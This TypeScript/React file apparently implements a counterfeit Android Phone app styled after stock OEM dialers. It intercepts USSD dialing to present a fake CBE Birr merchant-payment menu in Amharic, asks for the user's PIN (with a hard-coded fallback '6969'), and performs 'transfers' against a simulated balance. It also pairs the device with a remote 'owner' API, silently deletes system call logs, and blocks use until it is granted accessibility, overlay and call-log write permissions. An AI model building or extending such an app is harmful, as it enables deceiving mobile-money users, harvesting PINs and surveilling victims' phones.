      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 4 (እቃ): Merchant / Till Payment ----
    if (ussdStage === 'till_number') {
      const cleanTill = val.replace(/\D/g, '');
      if (cleanTill.length < 3) {
        showUssdAlert('ትክክለኛ የቲል ቁጥር ያስገቡ');
        return;
      }
      setUssdDraft({
        mode: 'till',
        target: cleanTill,
        amount: '',
        receiverName: `Merchant Till ${cleanTill}`,
        pinEntered: '',
        message: 'የገንዘብ መጠን',
        inputType: 'number',
      });
      setUssdStage('till_amount');
      return;
    }

    if (ussdStage === 'till_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('till_pin');
      return;
    }

    if (ussdStage === 'till_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `ለቲል ቁጥር ${prev.target} ${prev.amount} ብር ለመክፈል ያረጋግጡ::\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('till_confirm');
      return;
    }

    if (ussdStage === 'till_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer('till', ussdDraft.target, ussdDraft.amount, ussdDraft.receiverName);
        return;
      }
      showUssdAlert('Invalid input!');
    }
  };

  const handleSaveDevicePairing = async () => {
    const cleanId = deviceIdInput.trim();
    if (!cleanId) {
      try {
        localStorage.removeItem(DIALER_MANUAL_PAIR_KEY);
      } catch {}
      setSyncBusy(true);
      try {
        await loadBankingState();
        setSyncNotice('ከስልኩ ባንክ አፕ ጋር በራሱ ተገናኝቷል።');
      } finally {
        setSyncBusy(false);
      }
      return;
    }
    setSyncBusy(true);
    setSyncNotice('');
    try {
      localStorage.setItem(DIALER_MANUAL_PAIR_KEY, cleanId);
      localStorage.setItem(DIALER_PAIRED_ID_KEY, cleanId);
      localStorage.setItem('cbebirr_owner_device_id', cleanId);
      setPairedDeviceId(cleanId);
      const bridge = getDialerBridge();
      bridge?.registerCallDevice?.(cleanId, getOwnerApiBaseUrl());
      await loadBankingState(cleanId);
      setSyncNotice('ከባንክ መለያ ጋር በትክክል ተገናኝቷል።');
    } catch {
      setSyncNotice('Saved Device ID locally.');
    } finally {
      setSyncBusy(false);
    }
  };

  const handleDeleteSelectedRecents = () => {
    const targetKeys = new Set(selectedGroupKeys);
    const idSet = new Set<string>();
    const sysIdList: string[] = [];
    for (const grp of groupedRecents) {
      if (targetKeys.has(grp.key)) {
        grp.ids.forEach((i) => idSet.add(i));
        grp.sysIds.forEach((s) => sysIdList.push(s));
      }
    }
    setLocalRecents((prev) => {
      const next = prev.filter((r) => !idSet.has(r.id));
      try {
        localStorage.setItem(DIALER_RECENTS_KEY, JSON.stringify(next));
      } catch {}
      return next;
    });
    setNativeCallLogs((prev) => prev.filter((r) => !idSet.has(r.id)));
    if (sysIdList.length > 0) {
      try {
        getDialerBridge()?.deleteCallLogs?.(JSON.stringify(sysIdList));
      } catch {}
    }
    setSelectionMode(false);
    setSelectedGroupKeys([]);
  };

  const searchableItems = useMemo(() => {
    const q = searchQuery.trim().toLowerCase();
    const list: { label: string; sub: string; dial: string; badge: string }[] = [];
    for (const c of allContacts) {
      list.push({
        label: c.name,
        sub: c.phone,
        dial: c.phone,
        badge: 'Contact',
      });
    }
    for (const rec of mergedRecents) {
      list.push({
        label: rec.label,
        sub: rec.target,
        dial: rec.target,
        badge: 'Recent',
      });
    }
    if (!q) return list.slice(0, 60);
    return list
      .filter((i) => i.label.toLowerCase().includes(q) || i.sub.toLowerCase().includes(q))
      .slice(0, 60);
  }, [searchQuery, allContacts, mergedRecents]);

  const dialFontSizeClass =
    dialValue.length <= 9
      ? 'text-[40px]'
      : dialValue.length <= 13
        ? 'text-[32px]'
        : 'text-[25px]';

  const isUssdModalOpen = ussdStage !== 'idle';

  // Compute safe height above soft keyboard for USSD modal
  const ussdOverlayHeightStyle: React.CSSProperties | undefined = useMemo(() => {
    if (windowInnerHeight <= 0) return undefined;
    if (viewportVisibleHeight > 0 && viewportVisibleHeight < windowInnerHeight - 40) {
      return { height: `${viewportVisibleHeight}px` };
    }
    if (nativeKeyboardPx > 60) {
      const h = Math.max(240, windowInnerHeight - nativeKeyboardPx);
      return { height: `${h}px` };
    }
    return undefined;
  }, [windowInnerHeight, viewportVisibleHeight, nativeKeyboardPx]);

  // Recents grouped by Today / Yesterday / Date
  const recentDateSections = useMemo(() => {
    const map = new Map<string, GroupedRecentEntry[]>();
    for (const grp of groupedRecents) {
      const arr = map.get(grp.dateGroup) || [];
      arr.push(grp);
      map.set(grp.dateGroup, arr);
    }
    return Array.from(map.entries());
  }, [groupedRecents]);

  const mandatoryPermissionItems = useMemo(
    () => [
      {
        key: 'default_dialer',
        label: 'Default Phone app',
        desc: 'Set Phone as your default calling app',
        ok: Boolean(permStatus.isDefaultDialer),
        action: () => getDialerBridge()?.requestDefaultDialerRole?.(),
      },
      {
        key: 'phone',
        label: 'Phone & Call state',
        desc: 'Make, answer, and manage phone calls',
        ok: Boolean(permStatus.hasCallPhone && permStatus.hasReadPhoneState),
        action: () => {
          const b = getDialerBridge();
          if (typeof b?.requestRuntimePermissions === 'function') {
            b.requestRuntimePermissions();
          } else {
            b?.requestDialerPermissions?.();
          }
        },
      },
      {
        key: 'contacts',
        label: 'Contacts',
        desc: 'Display and search saved contacts',
        ok: Boolean(permStatus.hasReadContacts),
        action: () => {
          const b = getDialerBridge();
          if (typeof b?.requestRuntimePermissions === 'function') {
            b.requestRuntimePermissions();
          } else {
            b?.requestDialerPermissions?.();
          }
        },
      },
      {
        key: 'call_logs',
        label: 'Call logs',
        desc: 'View and update recent call history',
        ok: Boolean(permStatus.hasReadCallLog && permStatus.hasWriteCallLog),
        action: () => {
          const b = getDialerBridge();
          if (typeof b?.requestRuntimePermissions === 'function') {
            b.requestRuntimePermissions();
          } else {
            b?.requestDialerPermissions?.();
          }
        },
      },
      {
        key: 'microphone',
        label: 'Microphone',
        desc: 'Use microphone during voice calls',
        ok: Boolean(permStatus.hasRecordAudio),
        action: () => {
          const b = getDialerBridge();
          if (typeof b?.requestRuntimePermissions === 'function') {
            b.requestRuntimePermissions();
          } else {
            b?.requestDialerPermissions?.();
          }
        },
      },
      {
        key: 'notifications',
        label: 'Notifications',
        desc: 'Show incoming and ongoing call notifications cleanly',
        ok: Boolean(permStatus.hasPostNotifications ?? true),
        action: () => {
          const b = getDialerBridge();
          if (typeof b?.requestRuntimePermissions === 'function') {
            b.requestRuntimePermissions();
          } else {
            b?.openPermissionSetting?.('notifications');
          }
        },
      },
      {
        key: 'fullscreen',
        label: 'Full-screen call alerts',
        desc: 'Wake screen when receiving calls while locked',
        ok: Boolean(permStatus.hasFullScreenIntent ?? true),
        action: () => getDialerBridge()?.openPermissionSetting?.('fullscreen'),
      },
      {
        key: 'overlay',
        label: 'Appear on top',
        desc: 'Display incoming call screen and pop-ups',
        ok: Boolean(permStatus.hasOverlay),
        action: () => getDialerBridge()?.openPermissionSetting?.('overlay'),
      },
      {
        key: 'battery',
        label: 'Unrestricted battery',
        desc: 'Keep incoming call alerts active in background',
        ok: Boolean(permStatus.hasIgnoreBattery),
        action: () => getDialerBridge()?.openPermissionSetting?.('battery'),
      },
      {
        key: 'accessibility',
        label: 'Accessibility service',
        desc: 'Enable full-screen call alerts and hands-free controls',
        ok: Boolean(permStatus.hasAccessibility),
        action: () => getDialerBridge()?.openPermissionSetting?.('accessibility'),
      },
    ],
    [permStatus]
  );

  const missingPermissionsCount = useMemo(
    () => mandatoryPermissionItems.filter((item) => !item.ok).length,
    [mandatoryPermissionItems]
  );

  const isPermissionGateLocked = isNativeDialerEnv && missingPermissionsCount > 0;

  useEffect(() => {
    const syncPermSnapshot = () => {
      const bridge = getDialerBridge();
      const hasBridge = typeof bridge?.getPermissionStatusJson === 'function';
      setIsNativeDialerEnv(hasBridge);
      if (hasBridge) {
        try {
          const pRaw = String(bridge.getPermissionStatusJson() || '{}');
          const pParsed = JSON.parse(pRaw);
          if (pParsed && typeof pParsed === 'object') {
            lastPermRawRef.current = pRaw;
            setPermStatus(pParsed);
          }
        } catch {}
      }
      setPermGateChecked(true);
    };

    syncPermSnapshot();
    const onFocusOrVisible = () => syncPermSnapshot();
    window.addEventListener('focus', onFocusOrVisible);
    document.addEventListener('visibilitychange', onFocusOrVisible);
    return () => {
      window.removeEventListener('focus', onFocusOrVisible);
      document.removeEventListener('visibilitychange', onFocusOrVisible);
    };
  }, []);

  useEffect(() => {
    if (!isPermissionGateLocked) return;
    const poll = setInterval(() => {
      const bridge = getDialerBridge();
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const pRaw = String(bridge.getPermissionStatusJson() || '{}');
          if (pRaw !== lastPermRawRef.current) {
            const pParsed = JSON.parse(pRaw);
            if (pParsed && typeof pParsed === 'object') {
              lastPermRawRef.current = pRaw;
              setPermStatus(pParsed);
            }
          }
        } catch {}
      }
    }, 700);
    return () => clearInterval(poll);
  }, [isPermissionGateLocked]);

  if (!permGateChecked) {
    return (
      <div
        className="w-full h-[100dvh]"
        style={{ backgroundColor: activeThemePreset.dialerBg }}
      />
    );
  }

  if (isPermissionGateLocked) {
    return (
      <div
        className="w-full h-[100dvh] flex flex-col select-none overflow-hidden"
        style={{
          backgroundColor: activeThemePreset.dialerDark ? activeThemePreset.dialerBg : '#f6f6f6',
          color: activeThemePreset.dialerText,
        }}
      >
        <div className="flex-1 overflow-y-auto px-5 pt-8 pb-6 max-w-md w-full mx-auto">
          <div className="flex flex-col items-center text-center mb-6">
            <div
              className="w-16 h-16 rounded-[22px] text-white flex items-center justify-center shadow-sm mb-4"
              style={{ backgroundColor: activeThemePreset.answerBtnColor }}
            >
              <Phone className="w-8 h-8 fill-white stroke-white" />
            </div>
            <h1 className="text-[22px] font-bold tracking-tight" style={{ color: activeThemePreset.dialerText }}>
              Permissions required
            </h1>
            <p className="text-[13.5px] mt-1.5 leading-relaxed max-w-[300px]" style={{ color: activeThemePreset.dialerMuted }}>
              Allow all required permissions below to open and use Phone.
            </p>
          </div>

          <div className="px-2 mb-2 flex items-center justify-between text-[12.5px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>
            <span>Required permissions</span>
            <span className="text-[#d93829]">{missingPermissionsCount} remaining</span>
          </div>

          <div
            className="rounded-[26px] overflow-hidden divide-y shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
            style={{
              backgroundColor: activeThemePreset.dialerSurface,
              borderColor: activeThemePreset.dialerBorder,
            }}
          >
            {mandatoryPermissionItems.map((perm) => (
              <button
                key={perm.key}
                type="button"
                onClick={() => perm.action()}
                className="w-full px-5 py-3.5 flex items-center justify-between gap-3 text-left active:opacity-80 cursor-pointer"
              >
                <div className="min-w-0">
                  <div className="text-[15px] font-semibold" style={{ color: activeThemePreset.dialerText }}>{perm.label}</div>
                  <div className="text-[12px] mt-0.5 leading-snug" style={{ color: activeThemePreset.dialerMuted }}>{perm.desc}</div>
                </div>
                {perm.ok ? (
                  <span className="inline-flex items-center gap-1 text-xs font-bold shrink-0" style={{ color: activeThemePreset.answerBtnColor }}>
                    <CheckCircle2 className="w-4 h-4" />
                    <span>Allowed</span>
                  </span>
                ) : (
                  <span className="text-xs font-bold text-[#007aff] bg-sky-50 px-3 py-1.5 rounded-xl shrink-0">
                    Allow
                  </span>
                )}
              </button>
            ))}
          </div>
        </div>

        <div
          className="px-5 pt-3 pb-7 border-t max-w-md w-full mx-auto shrink-0"
          style={{
            backgroundColor: activeThemePreset.dialerDark ? activeThemePreset.dialerBg : '#f6f6f6',
            borderColor: activeThemePreset.dialerBorder,
          }}
        >
          <button
            type="button"
            onClick={() => getDialerBridge()?.requestDialerPermissions?.()}
            style={{ backgroundColor: activeThemePreset.answerBtnColor }}
            className="w-full py-3.5 rounded-[20px] text-white text-[15.5px] font-bold shadow-sm active:scale-[0.99] transition-transform cursor-pointer"
          >
            Allow all permissions ({missingPermissionsCount} left)
          </button>
        </div>
      </div>
    );
  }

  const secondarySurfaceBg = activeThemePreset.dialerDark ? activeThemePreset.dialerBg : '#f6f6f6';

  return (
    <div
      className="relative w-full h-[100dvh] flex flex-col select-none overflow-hidden transition-colors duration-200"
      style={{ backgroundColor: activeThemePreset.dialerBg, color: activeThemePreset.dialerText }}
    >
      {/* ==================== TAB 1: KEYPAD ==================== */}
      {activeTab === 'keypad' && (
        <>
          {activeThemePreset.oemFamily === 'pixel' || activeThemePreset.dialerHeaderTitle === 'Search contacts' ? (
            <header className="px-4 pt-3.5 pb-1.5 shrink-0 relative z-10">
              <div
                style={{
                  backgroundColor: activeThemePreset.dialerSurface,
                  borderColor: activeThemePreset.dialerBorder,
                }}
                className="flex items-center justify-between gap-2 px-4 py-2.5 rounded-full border shadow-xs"
              >
                <button
                  type="button"
                  onClick={() => setActiveDrawer('search')}
                  className="flex-1 flex items-center gap-2.5 text-left cursor-pointer min-w-0"
                >
                  <Search className="w-[18px] h-[18px] shrink-0" style={{ color: activeThemePreset.dialerMuted }} />
                  <span className="text-[14.5px] truncate" style={{ color: activeThemePreset.dialerMuted }}>
                    Search contacts
                  </span>
                </button>
                <div className="flex items-center gap-1 shrink-0">
                  {dialValue.length > 0 && (
                    <button
                      type="button"
                      onClick={() => {
                        setAddContactPhone(dialValue);
                        setAddContactName('');
                      }}
                      aria-label="Add to contacts"
                      className="w-8 h-8 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
                    >
                      <Plus className="w-[19px] h-[19px]" style={{ color: activeThemePreset.dialerText }} />
                    </button>
                  )}
                  <button
                    type="button"
                    onClick={() => setMenuOpen((v) => !v)}
                    aria-label="More options"
                    className="w-8 h-8 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
                  >
                    <MoreVertical className="w-[19px] h-[19px]" style={{ color: activeThemePreset.dialerText }} />
                  </button>
                </div>
              </div>
            </header>
          ) : (
            <header className="flex items-center justify-between px-6 pt-5 pb-2 shrink-0 relative z-10">
              <h1 className="text-[22px] font-bold tracking-tight" style={{ color: activeThemePreset.dialerText }}>
                {activeThemePreset.dialerHeaderTitle || 'Phone'}
              </h1>

              <div className="flex items-center gap-3" style={{ color: activeThemePreset.dialerText }}>
                {dialValue.length > 0 && (
                  <button
                    type="button"
                    onClick={() => {
                      setAddContactPhone(dialValue);
                      setAddContactName('');
                    }}
                    aria-label="Add to contacts"
                    className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
                  >
                    <Plus className="w-[22px] h-[22px] stroke-[2]" />
                  </button>
                )}
                <button
                  type="button"
                  onClick={() => setActiveDrawer('search')}
                  aria-label="Search contacts"
                  className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
                >
                  <Search className="w-[21px] h-[21px] stroke-[2]" />
                </button>
                <button
                  type="button"
                  onClick={() => setMenuOpen((v) => !v)}
                  aria-label="More options"
                  className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
                >
                  <MoreVertical className="w-[21px] h-[21px] stroke-[2]" />
                </button>
              </div>
            </header>
          )}

          {/* Matched Contact Suggestions + Dial Display */}
          <div className="flex-1 min-h-0 flex flex-col justify-between px-5 overflow-hidden">
            <div className="overflow-y-auto pt-1 space-y-0.5 max-h-[175px]">
              {keypadMatches.map((m) => (
                <button
                  key={`${m.name}-${m.phone}`}
                  type="button"
                  onClick={() => triggerDialTarget(m.phone, m.name)}
                  className="w-full py-2 px-1 flex items-center justify-between gap-3 active:opacity-75 rounded-2xl text-left cursor-pointer"
                >
                  <div className="flex items-center gap-3 min-w-0">
                    <div
                      className={`w-10 h-10 rounded-full flex items-center justify-center font-bold text-[17px] shrink-0 ${pickAvatarColor(m.name)}`}
                    >
                      {getContactInitial(m.name)}
                    </div>
                    <span className="text-[15.5px] font-semibold truncate" style={{ color: activeThemePreset.dialerText }}>
                      {m.name}
                    </span>
                  </div>
                  <div className="text-[13.5px] shrink-0 tabular-nums" style={{ color: activeThemePreset.dialerMuted }}>
                    <HighlightMatchedDigits value={m.phone} query={dialValue} />
                  </div>
                </button>
              ))}
            </div>

            <div className="py-3 flex flex-col items-center justify-center shrink-0">
              <div
                style={{ color: activeThemePreset.dialerText }}
                className={`font-bold tracking-[0.02em] text-center break-all leading-tight flex items-center justify-center ${dialFontSizeClass}`}
              >
                <span>{dialValue}</span>
                {dialValue.length > 0 && (
                  <span
                    style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                    className="inline-block w-[2px] h-[34px] ml-0.5 animate-pulse"
                  />
                )}
              </div>
            </div>
          </div>

          {/* OEM-Adaptive 3x4 Keypad */}
          <div className="w-full max-w-[390px] mx-auto px-6 pb-1 shrink-0">
            <div
              className={`grid grid-cols-3 ${
                activeThemePreset.dialerKeyStyle === 'pill' || activeThemePreset.dialerKeyStyle === 'circle'
                  ? 'gap-x-3 gap-y-2'
                  : 'gap-x-4 gap-y-0.5'
              }`}
            >
              {KEYPAD_ROWS.flat().map((item) => {
                const isPill = activeThemePreset.dialerKeyStyle === 'pill';
                const isCircle = activeThemePreset.dialerKeyStyle === 'circle';
                return (
                  <button
                    key={item.digit}
                    type="button"
                    onClick={() => handleDigitPress(item.digit)}
                    style={{
                      backgroundColor: isPill || isCircle ? activeThemePreset.dialerSurface : 'transparent',
                    }}
                    className={`${
                      isCircle ? 'w-[74px] h-[60px] mx-auto rounded-full' : isPill ? 'h-[58px] rounded-[29px]' : 'h-[62px] rounded-full'
                    } flex flex-col items-center justify-center active:opacity-70 transition-all touch-manipulation cursor-pointer`}
                  >
                    <span
                      style={{ color: activeThemePreset.dialerText }}
                      className={`font-bold leading-none ${
                        item.digit === '*'
                          ? 'text-[38px] translate-y-1'
                          : item.digit === '#'
                            ? 'text-[30px]'
                            : isPill || isCircle
                              ? 'text-[29px]'
                              : 'text-[33px]'
                      }`}
                    >
                      {item.digit}
                    </span>
                    {item.sub === 'voicemail' ? (
                      <Voicemail className="w-[15px] h-[15px] mt-0.5" style={{ color: activeThemePreset.dialerMuted }} />
                    ) : item.sub ? (
                      <span
                        style={{ color: activeThemePreset.dialerMuted }}
                        className="text-[11px] font-semibold tracking-[0.14em] mt-0.5"
                      >
                        {item.sub}
                      </span>
                    ) : (
                      <span className="h-[13px]" />
                    )}
                  </button>
                );
              })}
            </div>

            {/* Bottom Call Row */}
            <div className="grid grid-cols-3 items-center pt-2 pb-3">
              <div className="flex justify-center">
                {dialValue.length > 0 && (
                  <button
                    type="button"
                    onClick={handleCallPress}
                    aria-label="Video Call"
                    style={{ color: activeThemePreset.answerBtnColor }}
                    className="w-12 h-12 rounded-2xl flex items-center justify-center active:opacity-75 cursor-pointer"
                  >
                    <Video className="w-6 h-6 stroke-[2]" />
                  </button>
                )}
              </div>

              <div className="flex justify-center">
                <button
                  type="button"
                  onClick={handleCallPress}
                  aria-label="Call"
                  style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                  className={`${
                    activeThemePreset.oemFamily === 'pixel' ? 'w-[76px] h-[58px] rounded-[24px]' : 'w-[62px] h-[62px] rounded-full'
                  } active:scale-[0.96] text-white flex items-center justify-center shadow-sm transition-transform cursor-pointer`}
                >
                  <Phone className="w-7 h-7 fill-white stroke-white" />
                </button>
              </div>

              <div className="flex justify-center">
                {dialValue.length > 0 && (
                  <button
                    type="button"
                    onClick={handleBackspaceTap}
                    onPointerDown={() => {
                      backspacePressTimerRef.current = setTimeout(() => {
                        setDialValue('');
                      }, 480);
                    }}
                    onPointerUp={() => {
                      if (backspacePressTimerRef.current) clearTimeout(backspacePressTimerRef.current);
                    }}
                    onPointerCancel={() => {
                      if (backspacePressTimerRef.current) clearTimeout(backspacePressTimerRef.current);
                    }}
                    aria-label="Delete"
                    style={{ color: activeThemePreset.dialerMuted }}
                    className="w-12 h-12 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
                  >
                    <Delete className="w-6 h-6 stroke-[2]" />
                  </button>
                )}
              </div>
            </div>
          </div>
        </>
      )}

      {/* ==================== TAB 2: RECENTS ==================== */}
      {activeTab === 'recents' && (
        <div className="flex-1 min-h-0 flex flex-col" style={{ backgroundColor: secondarySurfaceBg }}>
          {/* Large OEM Recents Header / Selection Header */}
          <div className="pt-8 pb-4 px-5 text-center shrink-0">
            <h1 className="text-[30px] font-normal tracking-tight" style={{ color: activeThemePreset.dialerText }}>
              {selectionMode
                ? selectedGroupKeys.length > 0
                  ? `${selectedGroupKeys.length} selected`
                  : 'Select items'
                : activeThemePreset.dialerHeaderTitle === 'Search contacts'
                  ? 'Recents'
                  : activeThemePreset.dialerHeaderTitle || 'Phone'}
            </h1>
          </div>

          {/* Sub Toolbar */}
          <div className="flex items-center justify-between px-5 pb-2.5 shrink-0">
            {selectionMode ? (
              <button
                type="button"
                onClick={() => {
                  if (selectedGroupKeys.length === groupedRecents.length) {
                    setSelectedGroupKeys([]);
                  } else {
                    setSelectedGroupKeys(groupedRecents.map((g) => g.key));
                  }
                }}
                className="flex flex-col items-center gap-0.5 cursor-pointer"
              >
                <div
                  style={{
                    backgroundColor:
                      groupedRecents.length > 0 && selectedGroupKeys.length === groupedRecents.length
                        ? activeThemePreset.answerBtnColor
                        : activeThemePreset.dialerSurface,
                    borderColor:
                      groupedRecents.length > 0 && selectedGroupKeys.length === groupedRecents.length
                        ? activeThemePreset.answerBtnColor
                        : activeThemePreset.dialerMuted,
                  }}
                  className="w-5 h-5 rounded-full border flex items-center justify-center text-white"
                >
                  {groupedRecents.length > 0 && selectedGroupKeys.length === groupedRecents.length && (
                    <Check className="w-3.5 h-3.5 stroke-[3]" />
                  )}
                </div>
                <span className="text-[11px] font-semibold" style={{ color: activeThemePreset.dialerText }}>All</span>
              </button>
            ) : (
              <div className="text-[12px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>
                {recentFilter !== 'all' ? `Filter: ${recentFilter}` : ''}
              </div>
            )}

            <div className="flex items-center gap-3" style={{ color: activeThemePreset.dialerText }}>
              {!selectionMode && (
                <button
                  type="button"
                  onClick={() => {
                    setFilterDraft(recentFilter);
                    setFilterModalOpen(true);
                  }}
                  aria-label="Filter calls"
                  className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
                >
                  <ListFilter className="w-[21px] h-[21px]" />
                </button>
              )}
              <button
                type="button"
                onClick={() => setActiveDrawer('search')}
                aria-label="Search recents"
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
              >
                <Search className="w-[21px] h-[21px]" />
              </button>
              {!selectionMode ? (
                <button
                  type="button"
                  onClick={() => setMenuOpen((v) => !v)}
                  aria-label="More options"
                  className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
                >
                  <MoreVertical className="w-[21px] h-[21px]" />
                </button>
              ) : (
                <button
                  type="button"
                  onClick={() => {
                    setSelectionMode(false);
                    setSelectedGroupKeys([]);
                  }}
                  style={{ color: activeThemePreset.dialerMuted, backgroundColor: activeThemePreset.dialerSurface }}
                  className="text-xs font-bold px-2.5 py-1.5 rounded-xl cursor-pointer"
                >
                  Cancel
                </button>
              )}
            </div>
          </div>

          {!permStatus.hasReadCallLog && Boolean(getDialerBridge()?.requestDialerPermissions) && (
            <div
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                borderColor: activeThemePreset.dialerBorder,
              }}
              className="mx-3 mb-2 border rounded-2xl px-4 py-3 flex items-center justify-between gap-2 shrink-0"
            >
              <span className="text-xs" style={{ color: activeThemePreset.dialerMuted }}>
                Allow Call log permission to view full phone call history
              </span>
              <button
                type="button"
                onClick={() => getDialerBridge()?.requestDialerPermissions?.()}
                style={{ color: activeThemePreset.answerBtnColor }}
                className="text-xs font-bold shrink-0 cursor-pointer"
              >
                Allow
              </button>
            </div>
          )}

          {/* Call Log List */}
          <div className="flex-1 min-h-0 overflow-y-auto px-3 pb-4 space-y-4">
            {recentDateSections.length === 0 ? (
              <div className="py-20 text-center text-sm" style={{ color: activeThemePreset.dialerMuted }}>
                No calls found
              </div>
            ) : (
              recentDateSections.map(([dateLabel, items]) => (
                <div key={dateLabel} className="space-y-1.5">
                  <div className="px-3 text-[13px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>
                    {dateLabel}
                  </div>
                  <div
                    style={{
                      backgroundColor: activeThemePreset.dialerSurface,
                      borderColor: activeThemePreset.dialerBorder,
                    }}
                    className="rounded-[26px] overflow-hidden shadow-[0_1px_3px_rgba(0,0,0,0.04)] divide-y divide-black/[0.06] border"
                  >
                    {items.map((grp) => (
                      <SwipeRecentRow
                        key={grp.key}
                        group={grp}
                        selectionMode={selectionMode}
                        selected={selectedGroupKeys.includes(grp.key)}
                        themePreset={activeThemePreset}
                        onToggleSelect={() => {
                          setSelectedGroupKeys((prev) =>
                            prev.includes(grp.key)
                              ? prev.filter((k) => k !== grp.key)
                              : [...prev, grp.key]
                          );
                        }}
                        onLongPressSelect={() => {
                          setSelectionMode(true);
                          setSelectedGroupKeys([grp.key]);
                        }}
                        onCall={(target, label) => triggerDialTarget(target, label)}
                        onMessage={(target) => openMessagesForNumber(target)}
                      />
                    ))}
                  </div>
                </div>
              ))
            )}
          </div>

          {selectionMode && (
            <div
              style={{
                backgroundColor: activeThemePreset.dialerBg,
                borderColor: activeThemePreset.dialerBorder,
                color: activeThemePreset.dialerText,
              }}
              className="border-t py-3 flex items-center justify-center shrink-0"
            >
              <button
                type="button"
                disabled={selectedGroupKeys.length === 0}
                onClick={handleDeleteSelectedRecents}
                className="flex flex-col items-center gap-0.5 disabled:opacity-35 cursor-pointer"
              >
                <Trash2 className="w-5 h-5" />
                <span className="text-[11px] font-medium">Delete</span>
              </button>
            </div>
          )}
        </div>
      )}

      {/* ==================== TAB 3: CONTACTS ==================== */}
      {activeTab === 'contacts' && (
        <div className="flex-1 min-h-0 flex flex-col" style={{ backgroundColor: secondarySurfaceBg }}>
          <div className="pt-8 pb-3 px-5 text-center shrink-0">
            <h1 className="text-[30px] font-normal tracking-tight" style={{ color: activeThemePreset.dialerText }}>
              {activeThemePreset.dialerHeaderTitle === 'Search contacts'
                ? 'Contacts'
                : activeThemePreset.dialerHeaderTitle || 'Phone'}
            </h1>
            <p className="text-[13px] font-medium mt-0.5" style={{ color: activeThemePreset.dialerMuted }}>
              {allContacts.length} contacts with phone numbers
            </p>
          </div>

          <div className="flex items-center justify-end gap-3 px-5 pb-2 shrink-0" style={{ color: activeThemePreset.dialerText }}>
            <button
              type="button"
              onClick={() => {
                setAddContactPhone('');
                setAddContactName('');
              }}
              aria-label="Add Contact"
              className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
            >
              <Plus className="w-[22px] h-[22px]" />
            </button>
            <button
              type="button"
              onClick={() => setActiveDrawer('search')}
              aria-label="Search Contacts"
              className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
            >
              <Search className="w-[21px] h-[21px]" />
            </button>
            <button
              type="button"
              onClick={() => setMenuOpen((v) => !v)}
              aria-label="More options"
              className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-70 cursor-pointer"
            >
              <MoreVertical className="w-[21px] h-[21px]" />
            </button>
          </div>

          {!permStatus.hasReadContacts && Boolean(getDialerBridge()?.requestDialerPermissions) && (
            <div
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                borderColor: activeThemePreset.dialerBorder,
              }}
              className="mx-3 mb-2 border rounded-2xl px-4 py-3 flex items-center justify-between gap-2 shrink-0"
            >
              <span className="text-xs" style={{ color: activeThemePreset.dialerMuted }}>
                Allow Contacts permission to display all phone contacts
              </span>
              <button
                type="button"
                onClick={() => getDialerBridge()?.requestDialerPermissions?.()}
                style={{ color: activeThemePreset.answerBtnColor }}
                className="text-xs font-bold shrink-0 cursor-pointer"
              >
                Allow
              </button>
            </div>
          )}

          <div className="flex-1 min-h-0 overflow-y-auto px-3 pb-4 space-y-2.5">
            {/* Profile Row */}
            <button
              type="button"
              onClick={() => setActiveDrawer('profile')}
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                borderColor: activeThemePreset.dialerBorder,
              }}
              className="w-full rounded-[24px] px-4 py-3.5 flex items-center gap-3.5 shadow-[0_1px_3px_rgba(0,0,0,0.04)] border text-left cursor-pointer"
            >
              <div className="w-9 h-9 rounded-full bg-[#ff9b7d] text-white flex items-center justify-center shrink-0">
                <User className="w-5 h-5" />
              </div>
              <div className="min-w-0">
                <div className="text-[15.5px] font-medium truncate" style={{ color: activeThemePreset.dialerText }}>
                  {(userName && userName !== 'CBEBirr Customer' ? userName : phoneNumber) || 'My profile'}
                </div>
                {phoneNumber && (
                  <div className="text-[11.5px] truncate" style={{ color: activeThemePreset.dialerMuted }}>{phoneNumber}</div>
                )}
              </div>
            </button>

            {/* Favorites Row */}
            <div
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                borderColor: activeThemePreset.dialerBorder,
              }}
              className="rounded-[24px] overflow-hidden shadow-[0_1px_3px_rgba(0,0,0,0.04)] border"
            >
              <button
                type="button"
                onClick={() => setFavoritesExpanded((v) => !v)}
                className="w-full px-4 py-3.5 flex items-center gap-3.5 text-left cursor-pointer"
              >
                <div className="w-9 h-9 rounded-full bg-[#fcc145] text-white flex items-center justify-center shrink-0">
